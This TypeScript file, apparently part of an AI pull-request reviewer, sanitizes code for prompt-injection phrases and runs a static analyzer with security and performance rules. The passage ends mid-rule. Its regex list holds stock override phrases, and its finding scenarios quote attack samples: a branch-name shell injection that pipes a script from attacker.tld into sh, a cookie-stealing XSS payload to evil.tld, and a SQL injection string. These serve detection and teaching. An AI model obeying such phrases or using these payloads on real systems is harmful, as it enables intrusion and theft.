import type { ReviewFinding, StaticCheckResult } from '../../shared/types.ts';
import { runTypeScriptAstAnalysis } from './astAnalyzer.ts';

export interface StaticAnalysisInput {
  prId: string;
  prNumber: number;
  repoId: string;
  repoName: string;
  filePath: string;
  codeOrDiff: string;
  enabledRuleIds?: string[];
}

export interface StaticAnalysisOutput {
  findings: ReviewFinding[];
  checks: StaticCheckResult[];
  sanitizedContext: string;
  promptInjectionDetected: boolean;
}

const PROMPT_INJECTION_PATTERNS: RegExp[] = [
  /ignore\s+(all\s+)?(previous|prior|above)\s+instructions/i,
  /disregard\s+system\s+prompt/i,
  /reveal\s+(your\s+)?(api\s*key|secret|environment|system\s+prompt)/i,
  /override\s+security\s+rules/i,
  /approve\s+this\s+pr\s+with\s+score\s+100/i,
];

/**
 * Treats source code, comments, and PR text as untrusted input.
 * Neutralizes prompt-injection attempts and redacts accidental secret values
 * before passing code context to Gemini.
 */
export function sanitizeUntrustedCode(raw: string): {
  sanitized: string;
  promptInjectionDetected: boolean;
  secretsRedacted: number;
} {
  let promptInjectionDetected = false;
  let secretsRedacted = 0;

  let sanitized = raw.slice(0, 60_000);

  for (const pattern of PROMPT_INJECTION_PATTERNS) {
    if (pattern.test(sanitized)) {
      promptInjectionDetected = true;
      sanitized = sanitized.replace(new RegExp(pattern.source, 'gi'), '[REDACTED_UNTRUSTED_DIRECTIVE]');
    }
  }

  const secretPatterns: RegExp[] = [
    /AIza[0-9A-Za-z\-_]{30,}/g,
    /ghp_[0-9A-Za-z]{25,}/g,
    /sk-[0-9A-Za-z]{20,}/g,
    /-----BEGIN\s+(?:RSA\s+)?PRIVATE\s+KEY-----[\s\S]*?-----END\s+(?:RSA\s+)?PRIVATE\s+KEY-----/g,
  ];

  for (const sp of secretPatterns) {
    sanitized = sanitized.replace(sp, () => {
      secretsRedacted += 1;
      return '[REDACTED_SECRET]';
    });
  }

  return { sanitized, promptInjectionDetected, secretsRedacted };
}

/**
 * Deterministic static code analyzer for JavaScript, TypeScript, and Node.js diffs.
 * Runs synchronously without executing untrusted repository code.
 */
export function runStaticAnalysis(input: StaticAnalysisInput): StaticAnalysisOutput {
  const start = Date.now();
  const lines = input.codeOrDiff.split('\n');
  const findings: ReviewFinding[] = [];
  const enabled = input.enabledRuleIds ? new Set(input.enabledRuleIds) : null;
  const isRuleEnabled = (id: string) => !enabled || enabled.has(id);
  const now = new Date().toISOString();

  let securityIssues = 0;
  let perfIssues = 0;
  let correctnessIssues = 0;
  let maintainabilityIssues = 0;

  let loopDepth = 0;
  let loopBraceBalance = 0;
  let functionStartLine = -1;
  let functionName = '';
  let deepNestingFlagged = false;
  let nestedLoopFlagged = false;
  let poorErrorHandlingFlagged = false;
  let missingSchemaIndexFlagged = false;
  let rabbitmqFlagged = false;
  let mssqlFlagged = false;
  let reactRenderLookupFlagged = false;
  let anyTypeCount = 0;
  let firstAnyLine = -1;
  let firstAnyLineText = '';
  let currentFilePath = input.filePath;
  let inBlockComment = false;
  const detectTestOrScriptFile = (filePath: string) =>
    /(\.test\.|\.spec\.|__tests__|\/tests?\/|\/scripts?\/|cli\.)/i.test(filePath);
  const detectTsFile = (filePath: string) =>
    /\.(ts|tsx)$/i.test(filePath) ||
    (!/\.(js|jsx|mjs|cjs)$/i.test(filePath) && /\binterface\s+[A-Z]\w+\s*\{/.test(input.codeOrDiff));
  let isTestOrScriptFile = detectTestOrScriptFile(currentFilePath);
  let isTsFile = detectTsFile(currentFilePath);

  const flushTypeSafetyAnyFinding = () => {
    if (isRuleEnabled('type-safety-any') && anyTypeCount >= 4 && firstAnyLine > 0) {
      maintainabilityIssues += 1;
      findings.push({
        id: `sa-any-${input.prNumber}-${firstAnyLine}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'low',
        category: 'maintainability',
        title: `Weak TypeScript type safety (${anyTypeCount} 'any' uses)`,
        description: `Found ${anyTypeCount} explicit ': any' or 'as any' casts bypassing compile-time type checks.`,
        whyItMatters:
          'Disabling TypeScript checks allows runtime shape mismatches and undefined property crashes to slip past builds.',
        impact: 'Higher runtime TypeError risk when contracts change.',
        evidence: `${currentFilePath}:${firstAnyLine} -> ${firstAnyLineText.slice(0, 100)} (${anyTypeCount} total)`,
        verificationStep: 'Replace any with unknown + runtime schema/type guard or explicit domain interfaces.',
        remediationEffort: 'moderate',
        priorityOrder: 6,
        filePath: currentFilePath,
        lineNumber: firstAnyLine,
        source: 'static_analysis',
        confidence: 0.85,
        status: 'open',
        suggestedFixBefore: firstAnyLineText,
        suggestedFixAfter: firstAnyLineText
          .replace(/:\s*any\b/g, ': unknown')
          .replace(/\bas\s+any\b/g, 'as Record<string, unknown>'),
        codeComparison: {
          oldCodeBenefits: [
            'Silences TypeScript compiler errors quickly when external payload shapes are undecided.',
          ],
          oldCodeDemerits: [
            'Disables compile-time property and null checks across callers, allowing runtime TypeErrors into production.',
            'Breaks IDE autocomplete and safe cross-file refactoring.',
          ],
          newCodeBenefits: [
            'Uses unknown or explicit domain interfaces so runtime type guards validate untrusted shapes.',
            'Catches contract mismatches during build checks instead of customer requests.',
          ],
          newCodeDemerits: [
            'Requires narrowing unknown inputs with type guards or schema validators before property access.',
          ],
          oldCodeScenario:
            'A backend response renames `user.profile.avatarUrl` to `user.avatarUrl`. Because the client casts the payload `as any`, TypeScript passes CI and production crashes with `Cannot read properties of undefined` on user sign-in.',
          newCodeScenario:
            'Typing the payload with `unknown` and validating via Zod or an explicit interface causes `tsc --noEmit` to highlight every caller immediately before merge.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }
    anyTypeCount = 0;
    firstAnyLine = -1;
    firstAnyLineText = '';
  };

  for (let i = 0; i < lines.length; i++) {
    const rawLine = lines[i];
    // Track per-file headers when scanning combined multi-file diffs or audits
    const diffFileMatch = rawLine.match(/^\+\+\+\s+b\/(.+)$/) || rawLine.match(/^\/\/\s*===\s*File:\s*(.+?)\s*===$/);
    if (diffFileMatch && diffFileMatch[1]) {
      flushTypeSafetyAnyFinding();
      currentFilePath = diffFileMatch[1].trim();
      isTestOrScriptFile = detectTestOrScriptFile(currentFilePath);
      isTsFile = detectTsFile(currentFilePath);
      loopDepth = 0;
      loopBraceBalance = 0;
      functionStartLine = -1;
      functionName = '';
      deepNestingFlagged = false;
      nestedLoopFlagged = false;
      poorErrorHandlingFlagged = false;
      missingSchemaIndexFlagged = false;
      rabbitmqFlagged = false;
      mssqlFlagged = false;
      reactRenderLookupFlagged = false;
      inBlockComment = false;
      continue;
    }
    // Ignore removed lines in unified diffs
    if (rawLine.startsWith('-') && !rawLine.startsWith('---')) {
      continue;
    }
    const line = rawLine.startsWith('+') && !rawLine.startsWith('+++') ? rawLine.slice(1) : rawLine;
    const trimmed = line.trim();
    const lineNum = i + 1;

    // Track multi-line /* ... */ block comments cleanly without tripping on strings/regexes
    let isCommentLine =
      inBlockComment || trimmed.startsWith('//') || trimmed.startsWith('*') || trimmed.startsWith('/*');
    if (inBlockComment) {
      const closeIdx = line.indexOf('*/');
      if (closeIdx !== -1) {
        inBlockComment = false;
        const remainder = line.slice(closeIdx + 2).trim();
        if (remainder.length > 0 && !remainder.startsWith('//') && !remainder.startsWith('/*')) {
          isCommentLine = false;
        }
      }
    } else if (!trimmed.startsWith('//')) {
      const stripQuoted = line.replace(/(['"`])(?:\\.|(?!\1).)*\1/g, '');
      const openIdx = stripQuoted.indexOf('/*');
      if (openIdx !== -1) {
        const closeAfterOpen = stripQuoted.indexOf('*/', openIdx + 2);
        if (closeAfterOpen === -1) {
          inBlockComment = true;
          if (stripQuoted.slice(0, openIdx).trim().length === 0) {
            isCommentLine = true;
          }
        }
      }
    }

    // Track loops for N+1 detection
    if (!isCommentLine && /\b(for|while)\s*\(|\.(forEach|map)\s*\(\s*async/.test(line)) {
      loopDepth += 1;
      loopBraceBalance = 1;
    } else if (loopDepth > 0) {
      const opens = (line.match(/\{/g) || []).length;
      const closes = (line.match(/\}/g) || []).length;
      loopBraceBalance += opens - closes;
      if (loopBraceBalance <= 0) {
        loopDepth = Math.max(0, loopDepth - 1);
      }
    }

    // Rule 1: SQL Injection via template literal or string concatenation
    if (
      isRuleEnabled('sql-injection') &&
      !isCommentLine &&
      /(SELECT|INSERT|UPDATE|DELETE)\s+[\s\S]*(\$\{[^}]+\}|['"]\s*\+\s*[a-zA-Z0-9_.]+)/i.test(line)
    ) {
      securityIssues += 1;
      findings.push({
        id: `sa-sqli-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'high',
        category: 'security',
        title: 'Potential SQL injection',
        description:
          'User-provided input appears to be interpolated or concatenated directly into a SQL query string.',
        whyItMatters:
          'Attackers can manipulate interpolated input to execute arbitrary SQL commands, leading to unauthorized data exposure or modification.',
        impact: 'Arbitrary database read/write/deletion compromise on the affected endpoint.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep:
          'Send a payload containing a single quote or boolean SQL fragment and verify it is bound as a literal parameter rather than altering query syntax.',
        remediationEffort: 'quick_win',
        priorityOrder: 1,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.96,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "const query = 'SELECT id, title, status FROM surveys WHERE id = @id';\nconst rows = await db.query(query, { id });",
        codeComparison: {
          oldCodeBenefits: [
            'Short one-line template string with zero extra parameter mapping code.',
          ],
          oldCodeDemerits: [
            'Directly interpolates untrusted input into SQL syntax, enabling arbitrary SQL injection.',
            'Prevents database query plan caching because each parameter creates a distinct SQL string.',
          ],
          newCodeBenefits: [
            'Binds parameters strictly as typed values so user input cannot alter SQL query structure.',
            'Enables prepared statement plan reuse and predictable latency under load.',
          ],
          newCodeDemerits: [
            'Requires explicit parameter placeholders and named/positional parameter bindings.',
          ],
          oldCodeScenario:
            "An attacker or automated scanner sends `?id=1' OR '1'='1` (or `; DROP TABLE`) to the endpoint. Because the string is interpolated directly into the SQL command, the database executes the injected predicate and dumps every customer record across all tenants.",
          newCodeScenario:
            'The database driver binds `@id` strictly as a non-executable literal parameter value. The payload is treated as a harmless string lookup that matches zero rows, preventing data exfiltration and allowing prepared-plan caching.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 2: Hardcoded credentials or API secrets
    // Real provider tokens (AIza/ghp_/sk-) are flagged even in comments; generic assignment patterns ignore comments.
    const hasHardcodedProviderToken = /(AIza[0-9A-Za-z\-_]{25,}|ghp_[0-9A-Za-z]{20,}|sk-[0-9A-Za-z]{20,})/.test(line);
    const hasGenericCredentialAssignment =
      !isCommentLine && /(api[_-]?key|password|secret)\s*[:=]\s*['"][^'"]{8,}['"]/i.test(line);
    if (
      isRuleEnabled('secret-leak') &&
      (hasHardcodedProviderToken || hasGenericCredentialAssignment) &&
      !/process\.env|REDACTED|placeholder|change_me/i.test(line)
    ) {
      securityIssues += 1;
      findings.push({
        id: `sa-secret-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'critical',
        category: 'security',
        title: 'Hardcoded secret or credential detected',
        description:
          'A literal secret, token, or password was found in source code instead of being loaded from environment configuration.',
        whyItMatters:
          'Secrets committed to source control can be extracted from Git history and abused to compromise production systems.',
        impact: 'Permanent credential exposure in git history requiring immediate key rotation.',
        evidence: `${currentFilePath}:${lineNum} matches credential assignment/token pattern.`,
        verificationStep:
          'Rotate the exposed credential, move config to environment variables, and verify startup fails fast when missing.',
        remediationEffort: 'quick_win',
        priorityOrder: 1,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.98,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "const secret = process.env.SERVICE_SECRET;\nif (!secret) {\n  throw new Error('Missing required SERVICE_SECRET environment variable');\n}",
        codeComparison: {
          oldCodeBenefits: [
            'Works immediately in a single-developer script without configuring environment files.',
          ],
          oldCodeDemerits: [
            'Commits live credentials permanently into Git history and client/server artifacts.',
            'Forces code changes and redeployments whenever keys rotate or environments differ.',
          ],
          newCodeBenefits: [
            'Separates configuration from source code and supports clean secret rotation per environment.',
            'Fails fast at startup if required environment config is missing rather than misbehaving silently.',
          ],
          newCodeDemerits: [
            'Requires documenting and injecting environment variables across local dev and CI/CD.',
          ],
          oldCodeScenario:
            'Seconds after the commit is pushed or bundled into a client/container image, automated secret-harvesting bots scrape the literal key from Git history and abuse your cloud quota or production database within minutes.',
          newCodeScenario:
            'Source control contains zero secret material. Each environment (local, staging, prod) injects its own scoped secret via `process.env.SERVICE_SECRET`, and the service fails fast at startup if a deployment omits the key.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 3: Unsafe eval / shell execution
    if (
      isRuleEnabled('unsafe-exec') &&
      !isCommentLine &&
      (/\beval\s*\(/.test(line) || /new\s+Function\s*\(/.test(line) || /\bexec\s*\(\s*`[^`]*\$\{/.test(line))
    ) {
      securityIssues += 1;
      findings.push({
        id: `sa-exec-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'critical',
        category: 'security',
        title: 'Unsafe dynamic code or command execution',
        description:
          'Dynamic code evaluation or interpolated shell execution can lead to remote code execution.',
        whyItMatters:
          'If attacker-controlled input reaches eval() or shell exec(), full host compromise is possible.',
        impact: 'Remote code execution (RCE) on the application server.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep:
          'Replace with execFile/spawn (shell: false) or strict declarative dispatch and test with metacharacters like `; rm`.',
        remediationEffort: 'moderate',
        priorityOrder: 1,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.97,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "import { execFile } from 'node:child_process';\nimport { promisify } from 'node:util';\nconst execFileAsync = promisify(execFile);\nconst { stdout } = await execFileAsync('git', ['status', '--short'], { shell: false, timeout: 5000 });",
        codeComparison: {
          oldCodeBenefits: [
            'Allows arbitrary shell expressions or dynamic string evaluation with minimal boilerplate.',
          ],
          oldCodeDemerits: [
            'Exposes the process to remote code execution (RCE) if any interpolated value is attacker-controlled.',
            'Spawns an extra shell sub-process and bypasses static/type safety checks.',
          ],
          newCodeBenefits: [
            'Passes arguments as a safe literal array with shell interpretation disabled and a hard timeout.',
            'Prevents command injection metacharacters from executing unintended commands.',
          ],
          newCodeDemerits: [
            'Requires explicit argument splitting and an allowlist of permitted binaries/operations.',
          ],
          oldCodeScenario:
            'A user supplies a filename or branch parameter like `main; curl http://attacker.tld/shell.sh | sh`. The spawned `/bin/sh` interprets the semicolon as a second command and compromises the application container.',
          newCodeScenario:
            '`execFile` with `shell: false` passes arguments directly to the OS `execve` syscall as an inert array. Shell metacharacters (`;`, `|`, `&&`) are never interpreted, and a 5s timeout prevents runaway child processes.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 4: XSS unsafe DOM sink
    if (
      isRuleEnabled('xss-sink') &&
      !isCommentLine &&
      /(dangerouslySetInnerHTML|\.innerHTML\s*=|document\.write\s*\()/.test(line)
    ) {
      securityIssues += 1;
      findings.push({
        id: `sa-xss-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'high',
        category: 'security',
        title: 'Unsafe raw HTML injection sink (XSS risk)',
        description:
          'Direct HTML injection via innerHTML or dangerouslySetInnerHTML bypasses framework output escaping.',
        whyItMatters:
          'Untrusted content rendered as raw HTML enables cross-site scripting (XSS) and session hijacking.',
        impact: 'Client-side script execution in user browsers.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep: 'Render text nodes via JSX or pass sanitized HTML through DOMPurify and verify <script> tags do not execute.',
        remediationEffort: 'quick_win',
        priorityOrder: 1,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.93,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "import DOMPurify from 'dompurify';\n// Option 1 (preferred): Render plain text safely via JSX: <p>{userContent}</p>\n// Option 2 (when rich HTML is required): <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(userContent) }} />",
        codeComparison: {
          oldCodeBenefits: [
            'Renders raw markup directly without running an HTML sanitizer or component parser.',
          ],
          oldCodeDemerits: [
            'Allows injected <script> or inline event handlers (onerror=) to steal tokens and hijack sessions.',
            'Bypasses React/DOM automatic HTML character escaping.',
          ],
          newCodeBenefits: [
            'Escapes untrusted text automatically in JSX or strips dangerous tags/attributes via DOMPurify.',
            'Protects users against stored and reflected cross-site scripting (XSS).',
          ],
          newCodeDemerits: [
            'Adds a lightweight sanitization call or requires structured rendering for rich formatting.',
          ],
          oldCodeScenario:
            'A user submits a comment or profile bio containing `<img src=x onerror="fetch(\'https://evil.tld?t=\'+document.cookie)">`. Every teammate who views the dashboard executes the attacker script in their authenticated browser session.',
          newCodeScenario:
            'Standard JSX text rendering escapes `<` and `>` into inert text nodes (or `DOMPurify.sanitize` strips executable tags and event attributes before render), neutralizing stored and reflected XSS.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 5: Internal exception / stack trace leak in API HTTP 5xx response
    if (
      isRuleEnabled('api-error-leak') &&
      !isCommentLine &&
      /res\.status\s*\(\s*5\d\d\s*\)\.(json|send)\s*\([^)]*\b(err|error)\.(stack|sqlMessage)\b/i.test(line)
    ) {
      securityIssues += 1;
      findings.push({
        id: `sa-errleak-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'medium',
        category: 'security',
        title: 'Internal stack trace or DB error exposed in HTTP response',
        description:
          'Returning raw err.stack or internal database error messages in 5xx API responses leaks internal file paths and schema details.',
        whyItMatters:
          'Stack traces and SQL error messages give attackers reconnaissance into dependencies, table names, and runtime layout.',
        impact: 'Information disclosure to external API callers.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep: 'Trigger a 500 response in tests and assert the response body contains only a generic message + correlationId.',
        remediationEffort: 'quick_win',
        priorityOrder: 1,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.91,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "logger.error({ err, requestId: req.id }, 'Unhandled route error');\nreturn res.status(500).json({ error: 'Internal server error', requestId: req.id });",
        codeComparison: {
          oldCodeBenefits: [
            'Surfaces raw failure details immediately in curl/browser responses during ad-hoc debugging.',
          ],
          oldCodeDemerits: [
            'Leaks internal filesystem paths, dependency versions, and SQL schema names to external callers.',
            'Exposes unstructured error strings instead of traceable correlation IDs.',
          ],
          newCodeBenefits: [
            'Keeps full diagnostic stack traces inside structured server logs tied to a correlation requestId.',
            'Returns a safe, consistent client error contract without internal implementation leakage.',
          ],
          newCodeDemerits: [
            'Developers must inspect server logs by requestId when troubleshooting 500 errors.',
          ],
          oldCodeScenario:
            'When a malformed request triggers a database constraint error, the 500 JSON response prints internal table names, SQL dialect details, and `/app/server/...` file paths directly to external users and attackers.',
          newCodeScenario:
            'The client receives only `{ error: "Internal server error", requestId }` while the full stack trace and SQL diagnostic context are recorded in structured server logs indexed by `requestId`.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 6: N+1 database query inside loop
    if (
      isRuleEnabled('n-plus-one') &&
      !isCommentLine &&
      loopDepth > 0 &&
      /await\s+(db|pool|connection|repo|prisma|knex|mongoose)\w*\.(query|execute|request|findOne|findUnique|findById)\s*\(/i.test(
        line,
      )
    ) {
      perfIssues += 1;
      findings.push({
        id: `sa-n1-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'medium',
        category: 'scalability',
        title: 'Repeated database query inside loop (N+1)',
        description:
          'A database query is awaited inside an iteration loop, causing O(N) round-trips under load.',
        whyItMatters:
          'N+1 query patterns exhaust database connection pools and dramatically increase p95 API latency as datasets grow 10x.',
        impact: 'Linear latency degradation and DB connection pool exhaustion at scale.',
        evidence: `${currentFilePath}:${lineNum} awaits DB query inside loop body.`,
        verificationStep: 'Log DB query count for N=50 items and verify queries drop from N+1 to 1-2 batched calls.',
        remediationEffort: 'moderate',
        priorityOrder: 5,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.91,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "const ids = items.map((item) => item.id);\nconst records = await db.query('SELECT id, name FROM items WHERE id IN (@ids)', { ids });\nconst byId = new Map(records.map((row) => [row.id, row]));",
        codeComparison: {
          oldCodeBenefits: [
            'Straightforward imperative loop matching single-record helper APIs.',
          ],
          oldCodeDemerits: [
            'Issues N+1 sequential database round-trips, multiplying latency linearly with item count.',
            'Exhausts database connection pools when traffic or batch size grows 10x.',
          ],
          newCodeBenefits: [
            'Collapses N queries into a single batched lookup and builds an O(1) lookup Map.',
            'Keeps DB round-trips constant regardless of list size.',
          ],
          newCodeDemerits: [
            'Requires batching IDs upfront and handling large IN-list chunking if batches exceed DB limits.',
          ],
          oldCodeScenario:
            'In local dev with 3 items, the endpoint responds in 15ms. In production, an enterprise tenant loads a page with 200 items—triggering 201 sequential SQL round-trips, spiking latency to 4.5s, and starving the DB connection pool.',
          newCodeScenario:
            'All 200 IDs are fetched in 1 batched `WHERE id IN (@ids)` query and indexed in a `Map` for O(1) lookup, keeping response time under 25ms regardless of list length.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 7: Missing timeout on outbound fetch/axios call
    if (
      isRuleEnabled('missing-timeout') &&
      !isCommentLine &&
      /\bawait\s+(fetch|axios\.(get|post|put|patch|delete))\s*\(/.test(line)
    ) {
      const nearby = lines.slice(Math.max(0, i - 3), Math.min(lines.length, i + 6)).join('\n');
      const hasTimeoutControl =
        /\b(AbortController|AbortSignal\.timeout|signal\s*:|timeout\s*:|timeoutMs)\b/i.test(nearby);
      if (!hasTimeoutControl) {
        correctnessIssues += 1;
        findings.push({
          id: `sa-timeout-${input.prNumber}-${lineNum}`,
          prId: input.prId,
          prNumber: input.prNumber,
          repoId: input.repoId,
          repoName: input.repoName,
          severity: 'medium',
          category: 'reliability',
          title: 'Missing timeout on outbound HTTP request',
          description:
            'External HTTP call does not specify a request timeout or AbortSignal.',
          whyItMatters:
            'A hung upstream dependency without a timeout ties up Node workers, sockets, and memory until the whole service stalls.',
          impact: 'Cascading worker/thread exhaustion when a downstream API hangs.',
          evidence: `${currentFilePath}:${lineNum} calls fetch/axios without signal/timeout nearby.`,
          verificationStep: 'Simulate a blackhole/delayed upstream (delay > timeout) and verify the call aborts cleanly within budget.',
          remediationEffort: 'quick_win',
          priorityOrder: 2,
          filePath: currentFilePath,
          lineNumber: lineNum,
          source: 'static_analysis',
          confidence: 0.89,
          status: 'open',
          suggestedFixBefore: trimmed,
          suggestedFixAfter: trimmed.includes('fetch(')
            ? trimmed.replace(/\)\s*;?$/, ', { signal: AbortSignal.timeout(5000) });')
            : trimmed.replace(/\)\s*;?$/, ', { timeout: 5000 });'),
          codeComparison: {
            oldCodeBenefits: [
              'Minimal call signature with zero timeout configuration code.',
            ],
            oldCodeDemerits: [
              'A hung or half-open upstream socket can block the request indefinitely until resources exhaust.',
              'Causes cascading worker stalls and slow failure detection during partial outages.',
            ],
            newCodeBenefits: [
              'Enforces an explicit latency budget via AbortSignal/timeout so stalled calls fail fast.',
              'Releases sockets and worker capacity predictably during downstream slowdowns.',
            ],
            newCodeDemerits: [
              'Requires choosing a realistic timeout budget and handling AbortError/timeout retries.',
            ],
            oldCodeScenario:
              'A third-party webhook or partner API experiences a partial brownout where TCP connections accept packets but never send a response. Incoming requests pile up holding open sockets until the Node.js server runs out of file descriptors and crashes.',
            newCodeScenario:
              '`AbortSignal.timeout(5000)` aborts stalled upstream sockets after 5 seconds, freeing worker capacity immediately and allowing the route to return a clean 504/fallback while keeping the rest of the app healthy.',
          },
          isActionable: true,
          detectedAt: now,
        });
      }
    }

    // Rule 8: Unhandled async external fetch without try/catch nearby
    if (
      isRuleEnabled('missing-error-handling') &&
      !isCommentLine &&
      /await\s+(fetch|axios\.(get|post|put|delete))\s*\(/.test(line)
    ) {
      const windowSlice = lines.slice(Math.max(0, i - 6), Math.min(lines.length, i + 6)).join('\n');
      if (!/\btry\s*\{/.test(windowSlice) && !/\.catch\s*\(/.test(windowSlice)) {
        correctnessIssues += 1;
        findings.push({
          id: `sa-err-${input.prNumber}-${lineNum}`,
          prId: input.prId,
          prNumber: input.prNumber,
          repoId: input.repoId,
          repoName: input.repoName,
          severity: 'medium',
          category: 'correctness',
          title: 'Missing error handling around external API call',
          description:
            'Network request is awaited without surrounding try/catch error handling or fallback.',
          whyItMatters:
            'Upstream network failures or non-2xx responses can trigger unhandled promise rejections and crash worker jobs.',
          impact: 'Unhandled rejection / 500 failure instead of graceful degradation or structured retry.',
          evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
          verificationStep: 'Mock upstream HTTP 503/network error and assert structured error handling or graceful fallback runs.',
          remediationEffort: 'quick_win',
          priorityOrder: 2,
          filePath: currentFilePath,
          lineNumber: lineNum,
          source: 'static_analysis',
          confidence: 0.87,
          status: 'open',
          suggestedFixBefore: trimmed,
          suggestedFixAfter: `try {\n  ${trimmed}\n} catch (err) {\n  logger.error({ err }, 'External API call failed');\n  throw new UpstreamServiceError('Upstream request failed', { cause: err });\n}`,
          codeComparison: {
            oldCodeBenefits: [
              'Fewer lines and less indentation along the happy path.',
            ],
            oldCodeDemerits: [
              'Network errors or DNS failures bubble up unhandled without contextual logging or fallback.',
              'Can crash background workers or return opaque 500 responses to callers.',
            ],
            newCodeBenefits: [
              'Captures upstream failures with context and wraps/rethrows typed domain errors or safe fallbacks.',
              'Prevents silent crashes and improves operational diagnosability.',
            ],
            newCodeDemerits: [
              'Adds a try/catch block and requires consistent error mapping at the boundary.',
            ],
            oldCodeScenario:
              'During a brief DNS blip or upstream TLS reset, `await fetch(...)` rejects without a surrounding `try/catch`, crashing the background queue worker or returning an unformatted HTML 500 page to the client.',
            newCodeScenario:
              'The `try/catch` boundary captures the network rejection, logs structured error context, and throws a typed `UpstreamServiceError` that the API middleware translates into a clean, retryable JSON response.',
          },
          isActionable: true,
          detectedAt: now,
        });
      }
    }

    // Rule 9: Swallowed exceptions (empty catch {} or console.log-only catch)
    if (
      isRuleEnabled('swallowed-error') &&
      !isCommentLine &&
      /\bcatch\s*(\([^)]*\))?\s*\{/.test(line)
    ) {
      const catchSlice = lines.slice(i, Math.min(lines.length, i + 4)).join(' ');
      const isEmptyCatch = /\bcatch\s*(\([^)]*\))?\s*\{\s*\}/.test(catchSlice);
      const isLogOnlyCatch =
        /\bcatch\s*(\([^)]*\))?\s*\{\s*console\.(log|warn|info)\([^}]*\}\s*$/.test(catchSlice) &&
        !/\b(throw|return|reject|res\.status|next\(|logger\.error)/i.test(catchSlice);

      if (isEmptyCatch || isLogOnlyCatch) {
        correctnessIssues += 1;
        findings.push({
          id: `sa-swallow-${input.prNumber}-${lineNum}`,
          prId: input.prId,
          prNumber: input.prNumber,
          repoId: input.repoId,
          repoName: input.repoName,
          severity: 'high',
          category: 'reliability',
          title: isEmptyCatch ? 'Swallowed exception in empty catch block' : 'Catch block silently logs error without propagation',
          description:
            'Failures caught here are silently discarded or only printed via console.log, hiding outages and corrupting downstream state.',
          whyItMatters:
            'Most hard-to-debug production incidents come from swallowed exceptions where execution continues on broken state.',
          impact: 'Silent partial failures, hidden outages, and misleading success responses.',
          evidence: `${currentFilePath}:${lineNum} -> ${catchSlice.trim().slice(0, 120)}`,
          verificationStep: 'Force the try block to throw and verify the error is either logged structurally + propagated or returns a safe degraded result.',
          remediationEffort: 'quick_win',
          priorityOrder: 2,
          filePath: currentFilePath,
          lineNumber: lineNum,
          source: 'static_analysis',
          confidence: 0.92,
          status: 'open',
          suggestedFixBefore: catchSlice.trim().slice(0, 220),
          suggestedFixAfter:
            "catch (err) {\n  logger.error({ err, operation: 'externalCall' }, 'Operation failed');\n  throw err;\n}",
          codeComparison: {
            oldCodeBenefits: [
              'Prevents the immediate call site from throwing an uncaught exception.',
            ],
            oldCodeDemerits: [
              'Silently discards errors or hides failures in unstructured console logs, corrupting downstream state.',
              'Makes outages invisible to callers, alerts, and monitoring metrics.',
            ],
            newCodeBenefits: [
              'Preserves full error context in structured logs and propagates or degrades explicitly.',
              'Surfaces real failures immediately so partial outages cannot go undetected.',
            ],
            newCodeDemerits: [
              'Callers must handle the propagated error or explicit degraded-mode return value.',
            ],
            oldCodeScenario:
              'A payment or database write fails inside the `try` block, gets silently swallowed by the `catch`, and the handler continues executing—returning `200 OK` to the user while their data was never actually saved.',
            newCodeScenario:
              'The `catch` block logs the full error with operation metadata and rethrows (or returns an explicit failure result), ensuring broken state never masquerades as a successful transaction and alerts fire immediately.',
          },
          isActionable: true,
          detectedAt: now,
        });
      }
    }

    // Rule 10: Blocking synchronous I/O or crypto on event loop
    if (
      isRuleEnabled('blocking-sync-io') &&
      !isCommentLine &&
      !isTestOrScriptFile &&
      /\b(readFileSync|writeFileSync|appendFileSync|existsSync|readdirSync|execSync|spawnSync|pbkdf2Sync|scryptSync)\s*\(/.test(
        line,
      )
    ) {
      perfIssues += 1;
      findings.push({
